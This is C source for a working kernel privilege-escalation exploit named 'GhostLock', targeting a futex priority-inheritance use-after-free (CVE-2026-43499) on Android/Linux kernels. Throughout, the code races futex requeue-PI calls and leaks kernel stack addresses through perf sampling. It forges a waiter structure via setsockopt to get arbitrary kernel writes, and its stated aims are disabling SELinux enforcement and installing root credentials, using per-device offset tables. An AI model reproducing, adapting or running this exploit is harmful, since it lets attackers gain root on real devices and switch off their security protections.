/*
 * GhostLock — CVE-2026-43499 futex PI UAF exploit
 *
 * Phase 1: Write 1 — SELinux permissive (child-node PI write)
 * Phase 2: Write 2 — cred = init_cred (child-node PI write via perf task leak)
 */

#include "common.h"
#include "offsets.h"
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <linux/perf_event.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <sys/utsname.h>

const struct kernel_offsets *active_offsets = NULL;
static int g_sukisu_mode;
static const char *g_sukisu_ko_path;
static const char *g_sukisu_setup_path;

/* Override target.h _OFF macros with dynamic offsets from offsets.h table */
#undef SELINUX_ENFORCING_OFF
#undef INIT_CRED_OFF
#undef INIT_TASK_OFF
#undef INIT_UTS_NS_OFF
#undef EMPTY_ZERO_PAGE_OFF
#undef ROOT_TASK_GROUP_OFF
#undef KPTR_RESTRICT_OFF
#undef SELINUX_BLOB_SIZES_OFF
#undef SECURITY_HOOK_HEADS_OFF
#undef KMALLOC_CACHES_OFF
#undef ANON_PIPE_BUF_OPS_OFF
#undef ASHMEM_MISC_FOPS_OFF
#undef ASHMEM_FOPS_OFF
#undef ASHMEM_IOCTL_OFF
#undef ASHMEM_COMPAT_IOCTL_OFF
#undef ASHMEM_MMAP_OFF
#undef ASHMEM_OPEN_OFF
#undef ASHMEM_RELEASE_OFF
#undef ASHMEM_SHOW_FDINFO_OFF
#undef CONFIGFS_READ_ITER_OFF
#undef CONFIGFS_BIN_WRITE_ITER_OFF
#undef COPY_SPLICE_READ_OFF
#undef NOOP_LLSEEK_OFF
#undef CAP_CAPABLE_ACTIVE_OFF
#undef SLIDE_NFULNL_LOGGER_OFF
#undef SLIDE_LOGGERS_0_1_OFF
#undef SLIDE_RANDOM_BOOT_ID_DATA_OFF
#undef SLIDE_SYSCTL_BOOTID_OFF

#define SELINUX_ENFORCING_OFF         active_offsets->off_selinux_enforcing
#define INIT_CRED_OFF                 active_offsets->off_init_cred
#define INIT_TASK_OFF                 active_offsets->off_init_task
#define INIT_UTS_NS_OFF               active_offsets->off_init_uts_ns
#define EMPTY_ZERO_PAGE_OFF           active_offsets->off_empty_zero_page
#define ROOT_TASK_GROUP_OFF           active_offsets->off_root_task_group
#define KPTR_RESTRICT_OFF             active_offsets->off_kptr_restrict
#define SIG_ENFORCE_OFF               active_offsets->off_sig_enforce
#define SELINUX_BLOB_SIZES_OFF        active_offsets->off_selinux_blob_sizes
#define SECURITY_HOOK_HEADS_OFF       active_offsets->off_security_hook_heads
#define KMALLOC_CACHES_OFF            active_offsets->off_kmalloc_caches
#define ANON_PIPE_BUF_OPS_OFF         active_offsets->off_anon_pipe_buf_ops
#define ASHMEM_MISC_FOPS_OFF          active_offsets->off_ashmem_misc_fops
#define ASHMEM_FOPS_OFF               active_offsets->off_ashmem_fops
#define ASHMEM_IOCTL_OFF              active_offsets->off_ashmem_ioctl
#define ASHMEM_COMPAT_IOCTL_OFF       active_offsets->off_ashmem_compat_ioctl
#define ASHMEM_MMAP_OFF               active_offsets->off_ashmem_mmap
#define ASHMEM_OPEN_OFF               active_offsets->off_ashmem_open
#define ASHMEM_RELEASE_OFF            active_offsets->off_ashmem_release
#define ASHMEM_SHOW_FDINFO_OFF        active_offsets->off_ashmem_show_fdinfo
#define CONFIGFS_READ_ITER_OFF        active_offsets->off_configfs_read_iter
#define CONFIGFS_BIN_WRITE_ITER_OFF   active_offsets->off_configfs_bin_write_iter
#define COPY_SPLICE_READ_OFF          active_offsets->off_copy_splice_read
#define NOOP_LLSEEK_OFF               active_offsets->off_noop_llseek
#define CAP_CAPABLE_ACTIVE_OFF        active_offsets->off_cap_capable_active
#define SLIDE_NFULNL_LOGGER_OFF       active_offsets->off_slide_nfulnl_logger
#define SLIDE_LOGGERS_0_1_OFF         active_offsets->off_slide_loggers_0_1
#define SLIDE_RANDOM_BOOT_ID_DATA_OFF active_offsets->off_slide_boot_id
#define SLIDE_SYSCTL_BOOTID_OFF       active_offsets->off_slide_boot_id

/* Override struct field offsets (task_struct, etc.) with per-device values */
#include "runtime_struct_offsets.h"

static int select_offsets(void) {
  struct utsname uts;
  if (uname(&uts) < 0) return -1;
  pr_info("kernel: %s\n", uts.release);
  for (int i = 0; known_offsets[i].uname_r; i++) {
    if (strcmp(uts.release, known_offsets[i].uname_r) == 0) {
      active_offsets = &known_offsets[i];
      pr_success("offsets matched: %s\n", active_offsets->uname_r);
      /* Publish per-device symbol addresses that other TUs need. INIT_CRED
       * here expands via the redefined INIT_CRED_OFF above, i.e. the runtime
       * table entry rather than target.h's compile-time constant. */
      g_init_cred_image = INIT_CRED;
      if (active_offsets->kernel_phys_load) {
        p0_kernel_phys_load = active_offsets->kernel_phys_load;
      }
      pr_info("init_cred image=%016zx\n", (size_t)g_init_cred_image);
      return 0;
    }
  }
  pr_error("no offsets for kernel: %s\n", uts.release);
  pr_error("add this kernel to offsets.h and rebuild\n");
  return -1;
}

static struct timespec t0;
static void timer_reset(void) { clock_gettime(CLOCK_MONOTONIC, &t0); }
static double timer_ms(void) {
  struct timespec now;
  clock_gettime(CLOCK_MONOTONIC, &now);
  return (now.tv_sec - t0.tv_sec) * 1000.0 + (now.tv_nsec - t0.tv_nsec) / 1e6;
}
#define TIMER(label) pr_info("[T+%.0fms] %s\n", timer_ms(), label)

extern int pselect_custom_write;
extern uintptr_t pselect_custom_target;
extern uintptr_t pselect_custom_value;
extern int pselect_child_node;
void set_pselect_write_mode(uintptr_t target, uintptr_t value, int mode);
void clear_pselect_write(void);

uint32_t f_wait;
uint32_t f_pi_target;
uint32_t f_pi_chain;
atomic_int waiter_ready;
atomic_int waiter_waiting;
atomic_int owner_started;
atomic_int owner_chain_done;
atomic_int route_done;
atomic_int waiter_tid;
atomic_int punch_consume_go;
atomic_int punch_consume_stop;
atomic_int consumer_calls;
atomic_int consumer_success;
atomic_int main_route_delay_usec;
atomic_int pipe_prepare_request;
atomic_int pipe_prepare_done;
atomic_int dangle_go;
atomic_int dangle_done;
int memfd_leak;

typedef struct {
  uint32_t wait;
  uint32_t pi_target;
  uint32_t pi_chain;
  uint32_t dangle;
} route_words_t;
#define MAX_ROUTE_SETS 64
static route_words_t route_sets[MAX_ROUTE_SETS];
static int route_set_count;
static route_words_t *route_w;
static pthread_t main_waiter_th;
static pthread_t main_consumer_th;

void *waiter_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();
  route_words_t *rw = route_w;
  int tid = (int)syscall(SYS_gettid);
  atomic_store(&waiter_tid, tid);
  if (futex_op(&rw->pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0) != 0)
    pr_error("waiter lock chain errno=%d\n", errno);
  atomic_store(&waiter_ready, 1);
  while (!atomic_load(&owner_started)) usleep(1000);
  struct timespec timeout;
  SYSCHK(clock_gettime(CLOCK_MONOTONIC, &timeout));
  timeout.tv_sec += ROUTE_WAIT_SECONDS;
  atomic_store(&waiter_waiting, 1);
  futex_op(&rw->wait, FUTEX_WAIT_REQUEUE_PI, 0, &timeout, &rw->pi_target, 0);
  do_pselect_fake_lock_route();
  atomic_store(&route_done, 1);
  futex_op(&rw->pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  while (!atomic_load(&owner_chain_done)) usleep(1000);
  while (!atomic_load(&dangle_go)) usleep(1000);
  struct timespec dts;
  SYSCHK(clock_gettime(CLOCK_REALTIME, &dts));
  dts.tv_nsec += 100000000L;
  if (dts.tv_nsec >= 1000000000L) {
    dts.tv_sec++;
    dts.tv_nsec -= 1000000000L;
  }
  errno = 0;
  long dr = futex_op(&rw->dangle, FUTEX_LOCK_PI, 0, &dts, NULL, 0);
  pr_info("waiter dangle cleanup ret=%ld errno=%d\n", dr, errno);
  if (dr == 0) {
    futex_op(&rw->dangle, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  }
  atomic_store(&dangle_done, 1);
  return NULL;
}

void *owner_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();
  route_words_t *rw = route_w;
  long lock_target = futex_op(&rw->pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  if (lock_target != 0) pr_error("owner lock target errno=%d\n", errno);
  while (!atomic_load(&waiter_ready)) usleep(1000);
  atomic_store(&owner_started, 1);
  futex_op(&rw->pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  atomic_store(&owner_chain_done, 1);
  for (;;) sleep(1);
}

void *consumer_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();
  pin_to_core(CONSUMER_CORE);
  route_words_t *rw = route_w;
  int seen = 0;
  while (!atomic_load(&punch_consume_stop)) {
    int seq = atomic_load(&punch_consume_go);
    if (seq == 0 || seq == seen) {
      __asm__ volatile("yield" ::: "memory");
      continue;
    }
    seen = seq;
    int tid = atomic_load(&waiter_tid);
    int calls_this_seq = 0;
    while (!atomic_load(&punch_consume_stop) &&
           atomic_load(&punch_consume_go) == seq) {
      int delay_usec = atomic_load(&main_route_delay_usec);
      if (delay_usec > 0) usleep((useconds_t)delay_usec);
      for (int burst = 0; burst < PSELECT_CONSUMER_BURST_CALLS; burst++) {
        if (atomic_load(&punch_consume_stop) ||
            atomic_load(&punch_consume_go) != seq) break;
        atomic_fetch_add(&consumer_calls, 1);
        errno = 0;
        long sched_ret = sched_setattr_tid(tid, PSELECT_CONSUMER_NICE);
        if (sched_ret != 0) {
          struct timespec ft = {.tv_sec = 0, .tv_nsec = 50000000};
          long fret = futex_op(&rw->pi_target, FUTEX_LOCK_PI, 0, &ft, NULL, 0);
          if (fret == 0) {
            futex_op(&rw->pi_target, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
            sched_ret = 0;
          }
        }
        if (sched_ret == 0) atomic_fetch_add(&consumer_success, 1);
        calls_this_seq++;
        if (calls_this_seq >= CONSUMER_MAX_CALLS) {
          atomic_store(&punch_consume_go, 0);
          break;
        }
      }
    }
  }
  return NULL;
}

void reset_main_route_state(void) {
  if (route_set_count >= MAX_ROUTE_SETS) {
    pr_error("route word sets exhausted\n");
    route_set_count = 0;
  }
  route_w = &route_sets[route_set_count++];
  memset(route_w, 0, sizeof(*route_w));
  atomic_store(&waiter_ready, 0); atomic_store(&waiter_waiting, 0);
  atomic_store(&owner_started, 0); atomic_store(&owner_chain_done, 0);
  atomic_store(&route_done, 0); atomic_store(&waiter_tid, 0);
  atomic_store(&punch_consume_go, 0); atomic_store(&punch_consume_stop, 0);
  atomic_store(&consumer_calls, 0); atomic_store(&consumer_success, 0);
  atomic_store(&main_route_delay_usec, PSELECT_ENTER_DELAY_USEC);
  atomic_store(&pipe_prepare_request, 0); atomic_store(&pipe_prepare_done, 0);
  atomic_store(&dangle_go, 0); atomic_store(&dangle_done, 0);
  cfi_last_step = 0; cfi_last_errno = 0;
}

void run_main_route_threads(void) {
  reset_main_route_state();
  pthread_t owner;
  SYSCHK(pthread_create(&main_waiter_th, NULL, waiter_thread, NULL));
  SYSCHK(pthread_create(&owner, NULL, owner_thread, NULL));
  SYSCHK(pthread_create(&main_consumer_th, NULL, consumer_thread, NULL));
  while (!atomic_load(&waiter_waiting) || !atomic_load(&owner_started))
    usleep(1000);
  usleep(50000);
  errno = 0;
  futex_op(&route_w->wait, FUTEX_CMP_REQUEUE_PI, 1, (void *)1,
           &route_w->pi_target, 0);
  while (!atomic_load(&route_done)) usleep(5000);

  long dl = futex_op(&route_w->dangle, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  if (dl != 0) {
    pr_warning("main dangle lock errno=%d\n", errno);
  }
  atomic_store(&dangle_go, 1);
  for (int i = 0; i < 3000 && !atomic_load(&dangle_done); i++) usleep(1000);
  if (dl == 0) {
    futex_op(&route_w->dangle, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  }
  atomic_store(&punch_consume_stop, 1);
  pthread_join(main_consumer_th, NULL);
  pthread_join(main_waiter_th, NULL);
}

/* ---------------- alioth-style stack-stamping stage (k419) ---------------
 * W's stale rt_mutex_waiter is on its own kernel stack after
 * FUTEX_WAIT_REQUEUE_PI returns; stamp_waiter() then overlaps it with
 * do_ip_setsockopt's 264-byte copy onto the same stack (the family check fails
 * after the copy, which is fine).  H_B then triggers rb_erase_cached on the
 * forged tree_entry: writes *(right) = pc. */
#define STAGE_MCAST_BLOCK_SOURCE 43
#define STAGE_T2_TIMEOUT_MS 1500
#define STAGE_CL_TIMEOUT_MS 200
#define STAGE_WAITER_DEPTH 0x378
#define STAGE_STAMP_DEPTH  0x3f0
#define STAGE_STAMP_OFF(f) (STAGE_STAMP_DEPTH - STAGE_WAITER_DEPTH + (f))
#define STAGE_W_PC    0x00   /* tree_entry.__rb_parent_color */
#define STAGE_W_RIGHT 0x08   /* tree_entry.rb_right (write target) */
#define STAGE_W_LEFT  0x10   /* tree_entry.rb_left */
#define STAGE_W_TASK  0x30
#define STAGE_W_LOCK  0x38
#define STAGE_W_PRIO  0x40
#define STAGE_W_DLINE 0x48
/* init_stack from k419 kallsyms: image offset; address ends in 0x00 so the
 * SELinux enforcing byte becomes 0. */
#define STAGE_INIT_STACK_OFF 0x23F0000ULL

struct stage_fset {
  int L, L2, M1, M2, Bf, K;
  volatile int cl_req, cl_done, cl_ret;
  volatile uint64_t stack_base;
  volatile int leak_done;
  uint64_t pc, right, lock, task;
  volatile int abort, park;
  volatile int h_locked, h_unlock;
  volatile int t1_go, t1_owns_l, t1_blocked_m1;
  volatile int t2_go, t2_owns_m1, t2_done, t2_ret;
  volatile int w_owns_bf, w_owns_m2, w_queued, w_returned, w_ret;
  volatile int stamp_go, w_stamped, stamp_ret;
  volatile int hb_go, hb_started, hb_done, hb_ret;
  volatile int tid_w, tid_hb;
};
static struct stage_fset stage_fss[32];
static int stage_nfs;
static int stage_sock = -1;

static int stage_tid_of(void) { return (int)syscall(SYS_gettid); }

static void stage_ms(int n) {
  struct timespec ts = { .tv_sec = n / 1000, .tv_nsec = (long)(n % 1000) * 1000000L };
  nanosleep(&ts, NULL);
}

/* Keep failed-stage threads alive (and their vmap stacks mapped) but idle. */
static void stage_park(void) { for (;;) pause(); }

static void stage_waitv(struct stage_fset *fs, volatile int *p) {
  while (!*p) {
    if (fs->abort) stage_park();
    sched_yield();
  }
}

static int stage_waitms(volatile int *p, int lim) {
  for (int i = 0; i < lim; i++) { if (*p) return 1; stage_ms(1); }
  return *p ? 1 : 0;
}

static int stage_fut(int *u, int op, int val, void *to, int *u2, int v3) {
  long r;
  errno = 0;
  r = syscall(SYS_futex, u, op, val, to, u2, v3);
  return (r < 0) ? -errno : (int)r;
}

static int stage_lock_pi(int *u) {
  return stage_fut(u, FUTEX_LOCK_PI | FUTEX_PRIVATE_FLAG, 0, NULL, NULL, 0);
}

static int stage_lock_pi_to(int *u, long ms_to) {
  struct timespec ts;
  clock_gettime(CLOCK_REALTIME, &ts);
  ts.tv_sec += ms_to / 1000;
  ts.tv_nsec += (ms_to % 1000) * 1000000L;
  if (ts.tv_nsec >= 1000000000L) { ts.tv_sec++; ts.tv_nsec -= 1000000000L; }
  return stage_fut(u, FUTEX_LOCK_PI | FUTEX_PRIVATE_FLAG, 0, &ts, NULL, 0);
}

static int stage_unlock_pi(int *u) {
  return stage_fut(u, FUTEX_UNLOCK_PI | FUTEX_PRIVATE_FLAG, 0, NULL, NULL, 0);
}

static int stage_cmp_requeue_pi(int *u, int *u2) {
  return stage_fut(u, FUTEX_CMP_REQUEUE_PI | FUTEX_PRIVATE_FLAG, 1,
                   (void *)(uintptr_t)1, u2, 0);
}

/* ---------------- perf self-stack leak -------------------------------- */
struct stage_prec { uint64_t ip, sp; };

static int stage_perf_open(void) {
  struct perf_event_attr pe;
  memset(&pe, 0, sizeof(pe));
  pe.type = PERF_TYPE_SOFTWARE;
  pe.size = sizeof(pe);
  pe.config = PERF_COUNT_SW_CPU_CLOCK;
  pe.sample_period = 60;
  pe.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
  pe.sample_regs_intr = (1ULL << 33) - 1;
  pe.wakeup_events = 64;
  pe.exclude_user = 1;
  pe.exclude_hv = 1;
  pe.disabled = 1;
  return (int)syscall(__NR_perf_event_open, &pe, 0, -1, -1, 0);
}

static int stage_collect(struct stage_prec *out, int max) {
  int fd = stage_perf_open();
  size_t data_sz = 4096 * 1024;
  void *base;
  uint64_t head, tail;
  int n = 0;

  if (fd < 0) { pr_warning("[stage] perf_event_open errno=%d\n", errno); return 0; }
  base = mmap(NULL, data_sz + 4096, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
  if (base == MAP_FAILED) { pr_warning("[stage] perf mmap errno=%d\n", errno); close(fd); return 0; }
  ioctl(fd, PERF_EVENT_IOC_RESET, 0);
  ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
  for (long i = 0; i < 400000L; i++) syscall(SYS_getppid);
  ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
  {
    struct perf_event_mmap_page *meta = base;
    unsigned char *data = (unsigned char *)base + 4096;
    head = meta->data_head;
    __sync_synchronize();
    tail = meta->data_tail;
    while (tail < head && n < max) {
      struct perf_event_header hdr;
      size_t off = tail % data_sz;
      memcpy(&hdr, data + off, sizeof(hdr));
      if (hdr.size < sizeof(hdr) || tail + hdr.size > head) break;
      if (hdr.type == PERF_RECORD_SAMPLE) {
        unsigned char *p = data + off + sizeof(hdr);
        uint64_t regs[33];
        memcpy(&out[n].ip, p, 8);
        p += 16;
        memcpy(regs, p, sizeof(regs));
        out[n].sp = regs[31];
        n++;
      }
      tail += hdr.size;
    }
    meta->data_tail = tail;
  }
  munmap(base, data_sz + 4096);
  close(fd);
  return n;
}

static uint64_t stage_leak_own_stack(void) {
  enum { NS = 8192, NB = 128 };
  struct stage_prec *rs = malloc(NS * sizeof(*rs));
  uint64_t blocks[NB] = {0}, lo = ~0ULL, maj = 0;
  int bcnt[NB] = {0};
  int n, i, k, nb = 0, ok = 0, best = 0;

  if (!rs) return 0;
  n = stage_collect(rs, NS);
  for (i = 0; i < n; i++) {
    uint64_t sp = rs[i].sp, b;
    if ((sp >> 40) != 0xffffffULL) continue;
    b = sp & ~0x3fffULL;
    for (k = 0; k < nb; k++) if (blocks[k] == b) break;
    if (k == nb) {
      if (nb >= NB) continue;
      blocks[nb] = b; bcnt[nb] = 0; nb++;
    }
    if (sp < lo) lo = sp;
    ok++;
    if (++bcnt[k] > best) { best = bcnt[k]; maj = b; }
  }
  free(rs);
  if (ok < 16 || !maj || best * 2 <= ok) {
    pr_warning("[stage] W stack leak failed n=%d ok=%d best=%d/%d base=%llx\n",
               n, ok, best, ok, (unsigned long long)maj);
    return 0;
  }
  pr_info("[stage] W stack n=%d ok=%d lo=%llx base=%llx votes=%d/%d\n",
          n, ok, (unsigned long long)lo, (unsigned long long)maj, best, ok);
  return maj;
}

static void stage_dangle_drop(struct stage_fset *fs) {
  int req = fs->cl_req;
  fs->cl_ret = stage_lock_pi_to(&fs->K, STAGE_CL_TIMEOUT_MS);
  __sync_synchronize();
  fs->cl_done = req;
  __sync_synchronize();
}

static int stage_cleanup(struct stage_fset *fs) {
  int req, i, r;

  if (!fs->w_returned) return 0;
  r = stage_lock_pi(&fs->K);
  if (r) { pr_warning("[stage] cleanup lock K=%d\n", r); return 1; }
  req = fs->cl_done + 1;
  __sync_synchronize();
  fs->cl_req = req;
  __sync_synchronize();
  for (i = 0; i < 3000 && fs->cl_done != req; i++) stage_ms(1);
  stage_unlock_pi(&fs->K);
  if (fs->cl_done != req) { pr_warning("[stage] cleanup no ack\n"); return 2; }
  pr_info("[stage] cleanup ret=%d\n", fs->cl_ret);
  return (fs->cl_ret == -ETIMEDOUT) ? 0 : 3;
}

static void stage_stamp_waiter(struct stage_fset *fs) {
  unsigned char buf[0x108];
  int r;

  memset(buf, 0, sizeof(buf));
  *(uint16_t *)(buf + 0x08) = AF_INET;
  *(uint16_t *)(buf + 0x88) = AF_INET;
  *(uint64_t *)(buf + STAGE_STAMP_OFF(STAGE_W_PC))    = fs->pc;
  *(uint64_t *)(buf + STAGE_STAMP_OFF(STAGE_W_RIGHT)) = fs->right;
  *(uint64_t *)(buf + STAGE_STAMP_OFF(STAGE_W_LEFT))  = 0;
  *(uint64_t *)(buf + STAGE_STAMP_OFF(STAGE_W_TASK))  = fs->task;
  *(uint64_t *)(buf + STAGE_STAMP_OFF(STAGE_W_LOCK))  = fs->lock;
  *(uint32_t *)(buf + STAGE_STAMP_OFF(STAGE_W_PRIO))  = 111;
  *(uint64_t *)(buf + STAGE_STAMP_OFF(STAGE_W_DLINE)) = 0;
  errno = 0;
  r = setsockopt(stage_sock, IPPROTO_IP, STAGE_MCAST_BLOCK_SOURCE, buf, sizeof(buf));
  fs->stamp_ret = (r < 0) ? -errno : r;
}

static void *stage_w_thr(void *a) {
  struct stage_fset *fs = a;
  int r, seen = 0, stamped = 0;
  fs->tid_w = stage_tid_of();
  fs->stack_base = stage_leak_own_stack();
  fs->leak_done = 1;
  __sync_synchronize();
  if (!fs->stack_base) stage_park();
  stage_lock_pi(&fs->Bf);
  fs->w_owns_bf = 1;
  __sync_synchronize();
  stage_lock_pi(&fs->M2);
  fs->w_owns_m2 = 1;
  __sync_synchronize();

  stage_waitv(fs, &fs->w_queued);
  r = stage_fut(&fs->L2, FUTEX_WAIT_REQUEUE_PI | FUTEX_PRIVATE_FLAG, 0, NULL, &fs->L, 0);
  fs->w_ret = r;
  fs->w_returned = 1;
  __sync_synchronize();

  /* Wait for the stamp while sched_yield is still safe: the setsockopt copy
   * rewrites the whole forged waiter afterwards. */
  while (!stamped) {
    if (fs->stamp_go) {
      stage_stamp_waiter(fs);
      stamped = 1;
      fs->w_stamped = 1;
      __sync_synchronize();
      break;
    }
    if (fs->park || fs->abort) stage_park();
    sched_yield();
  }
  /* No syscalls until the trigger: sched_yield -> __schedule ->
   * update_task_ravg/check_and_switch_context reaches stack depth ~0x400
   * and overwrites the stamped waiter at depth 0x378. */
  for (;;) {
    if (fs->cl_req != seen) {
      seen = fs->cl_req;
      stage_dangle_drop(fs);
    }
    if (fs->park || fs->abort) stage_park();
  }
  return NULL;
}

static void *stage_h_thr(void *a) {
  struct stage_fset *fs = a;
  stage_lock_pi(&fs->L);
  fs->h_locked = 1;
  __sync_synchronize();
  stage_waitv(fs, &fs->h_unlock);
  stage_unlock_pi(&fs->L);
  return NULL;
}

static void *stage_t1_thr(void *a) {
  struct stage_fset *fs = a;
  stage_waitv(fs, &fs->t1_go);
  stage_lock_pi(&fs->L);
  fs->t1_owns_l = 1;
  __sync_synchronize();
  stage_ms(20);
  fs->t1_blocked_m1 = 1;
  __sync_synchronize();
  stage_lock_pi(&fs->M1);
  return NULL;
}

static void *stage_t2_thr(void *a) {
  struct stage_fset *fs = a;
  stage_waitv(fs, &fs->t2_go);
  stage_lock_pi(&fs->M1);
  fs->t2_owns_m1 = 1;
  __sync_synchronize();
  stage_ms(20);
  fs->t2_ret = stage_lock_pi_to(&fs->M2, STAGE_T2_TIMEOUT_MS);
  fs->t2_done = 1;
  __sync_synchronize();
  return NULL;
}

static void *stage_hb_thr(void *a) {
  struct stage_fset *fs = a;
  fs->tid_hb = stage_tid_of();
  fs->hb_started = 1;
  __sync_synchronize();
  stage_waitv(fs, &fs->hb_go);
  fs->hb_ret = stage_lock_pi(&fs->Bf);
  fs->hb_done = 1;
  __sync_synchronize();
  return NULL;
}

static int stage_task_state(int tid) {
  char path[64], buf[256];
  char *rp;
  int fd, n;

  if (tid <= 0) return -1;
  snprintf(path, sizeof(path), "/proc/self/task/%d/stat", tid);
  fd = open(path, O_RDONLY);
  if (fd < 0) return -1;
  n = (int)read(fd, buf, sizeof(buf) - 1);
  close(fd);
  if (n <= 0) return -1;
  buf[n] = 0;
  rp = strrchr(buf, ')');
  if (!rp || rp[1] != ' ' || !rp[2]) return -1;
  return (unsigned char)rp[2];
}

static int stage_task_nvcsw(int tid) {
  static const char key[] = "voluntary_ctxt_switches:";
  char path[64], buf[2048];
  char *p;
  int fd, n;

  if (tid <= 0) return -1;
  snprintf(path, sizeof(path), "/proc/self/task/%d/status", tid);
  fd = open(path, O_RDONLY);
  if (fd < 0) return -1;
  n = (int)read(fd, buf, sizeof(buf) - 1);
  close(fd);
  if (n <= 0) return -1;
  buf[n] = 0;
  p = strstr(buf, key);
  if (!p) return -1;
  p += sizeof(key) - 1;
  while (*p == ' ' || *p == '\t') p++;
  return atoi(p);
}

static int stage_spawn(pthread_t *th, void *(*fn)(void *), struct stage_fset *fs) {
  int r = pthread_create(th, NULL, fn, fs);
  if (r) pr_warning("[stage] pthread_create failed=%d\n", r);
  return r;
}

static void stage_abort(struct stage_fset *fs, int do_cleanup) {
  if (do_cleanup && fs->w_returned) {
    int cr = stage_cleanup(fs);
    if (cr) pr_warning("[stage] abort cleanup=%d\n", cr);
  }
  fs->park = 1;
  __sync_synchronize();
  fs->abort = 1;
  __sync_synchronize();
}

/* One full stage: trigger rb_erase_cached write *(right) = pc. */
static int run_stack_stage(uint64_t pc, uint64_t right) {
  pthread_t thH, thT1, thT2, thW, thHB;
  struct stage_fset *fs;
  int r1, r2, i;

  if (stage_nfs >= 32) { pr_warning("[stage] out of futex slots\n"); return 1; }
  if (stage_sock < 0) {
    stage_sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (stage_sock < 0) { pr_warning("[stage] socket errno=%d\n", errno); return 1; }
  }
  fs = &stage_fss[stage_nfs++];
  memset((void *)fs, 0, sizeof(*fs));
  fs->pc = pc;
  fs->right = right;
  fs->task = text_addr(INIT_TASK);
  fs->lock = 0;

  pr_info("[stage] pc=%llx right=%llx\n",
          (unsigned long long)pc, (unsigned long long)right);
  /* Every stage thread must be free to run on any CPU; inheriting main's
   * stable affinity makes the trigger/cleanup handshake starve on one core. */
  reset_cpu_pin();
  if (stage_spawn(&thW, stage_w_thr, fs)) { stage_abort(fs, 0); return 1; }
  for (i = 0; i < 3000 && !fs->leak_done; i++) stage_ms(1);
  if (!fs->leak_done || !fs->stack_base) {
    pr_warning("[stage] W stack leak failed\n");
    stage_abort(fs, 0);
    return 1;
  }
  fs->lock = fs->stack_base + 0x100;

  if (stage_spawn(&thH, stage_h_thr, fs) ||
      stage_spawn(&thT1, stage_t1_thr, fs) ||
      stage_spawn(&thT2, stage_t2_thr, fs) ||
      stage_spawn(&thHB, stage_hb_thr, fs)) {
    stage_abort(fs, 0);
    return 1;
  }

  if (!stage_waitms(&fs->h_locked, 3000) ||
      !stage_waitms(&fs->w_owns_bf, 3000) ||
      !stage_waitms(&fs->w_owns_m2, 3000)) {
    pr_warning("[stage] setup wait failed\n");
    stage_abort(fs, 0);
    return 1;
  }

  fs->t2_go = 1; __sync_synchronize();
  if (!stage_waitms(&fs->t2_owns_m1, 3000)) {
    pr_warning("[stage] T2 no M1\n");
    stage_abort(fs, 0);
    return 1;
  }
  stage_ms(120);
  fs->t1_go = 1; __sync_synchronize();
  stage_ms(150);
  fs->h_unlock = 1; __sync_synchronize();
  if (!stage_waitms(&fs->t1_owns_l, 3000)) {
    pr_warning("[stage] T1 no L\n");
    stage_abort(fs, 0);
    return 1;
  }
  stage_ms(150);
  if (!stage_waitms(&fs->t1_blocked_m1, 3000)) {
    pr_warning("[stage] T1 no block\n");
    stage_abort(fs, 0);
    return 1;
  }
  stage_ms(250);

  fs->w_queued = 1; __sync_synchronize();
  stage_ms(250);
  r1 = stage_cmp_requeue_pi(&fs->L2, &fs->L);
  if (r1 != -EDEADLK) {
    pr_warning("[stage] requeue#1=%d\n", r1);
    stage_ms(200);
    stage_abort(fs, 1);
    return 1;
  }
  fs->L = 0; __sync_synchronize();
  stage_ms(50);
  r2 = stage_cmp_requeue_pi(&fs->L2, &fs->L);
  (void)r2;
  if (!stage_waitms(&fs->w_returned, 3000)) {
    pr_warning("[stage] W did not return\n");
    stage_abort(fs, 1);
    return 2;
  }
  if (!stage_waitms(&fs->t2_done, STAGE_T2_TIMEOUT_MS + 3000)) {
    pr_warning("[stage] T2 timeout\n");
    stage_abort(fs, 1);
    return 2;
  }
  fs->stamp_go = 1; __sync_synchronize();
  if (!stage_waitms(&fs->w_stamped, 3000)) {
    pr_warning("[stage] W did not stamp\n");
    stage_abort(fs, 1);
    return 2;
  }
  if (!stage_waitms(&fs->hb_started, 3000)) {
    pr_warning("[stage] HB not ready\n");
    stage_abort(fs, 1);
    return 1;
  }
  {
    int pr = setpriority(PRIO_PROCESS, (id_t)fs->tid_hb, -10);
    if (pr) pr_warning("[stage] setpriority HB errno=%d\n", errno);
  }
  stage_ms(30);
  pr_info("[stage] trigger\n");
  {
    int base_nv = stage_task_nvcsw((int)fs->tid_hb);
    int settled = 0, stat_ok = 0, nv_ok = base_nv >= 0, st = 0;

    fs->hb_go = 1; __sync_synchronize();
    /* H_B blocks in futex_lock_pi(Bf) forever; wait until it has actually
     * slept there (state asleep and voluntary switch count advanced) before
     * cleanup mutates W's pi_blocked_on. */
    for (i = 0; i < 5000; i++) {
      if (fs->hb_done) { settled = 1; break; }
      st = stage_task_state((int)fs->tid_hb);
      if (st > 0) {
        stat_ok = 1;
        if (st == 'S' || st == 'D' || st == 'I') {
          if (!nv_ok || stage_task_nvcsw((int)fs->tid_hb) > base_nv) {
            settled = 1;
            break;
          }
        }
      }
      stage_ms(1);
    }
    if (settled) {
      if (!fs->hb_done) stage_ms(50);
    } else if (!stat_ok) {
      pr_warning("[stage] HB stat unavailable, fixed trigger wait\n");
      stage_ms(300);
    } else {
      pr_warning("[stage] HB did not block state=%d\n", st);
      stage_abort(fs, 0);
      return 1;
    }
  }
  {
    int cr = stage_cleanup(fs);
    if (cr) pr_warning("[stage] cleanup failed=%d\n", cr);
  }
  fs->park = 1;
  __sync_synchronize();
  return 0;
}

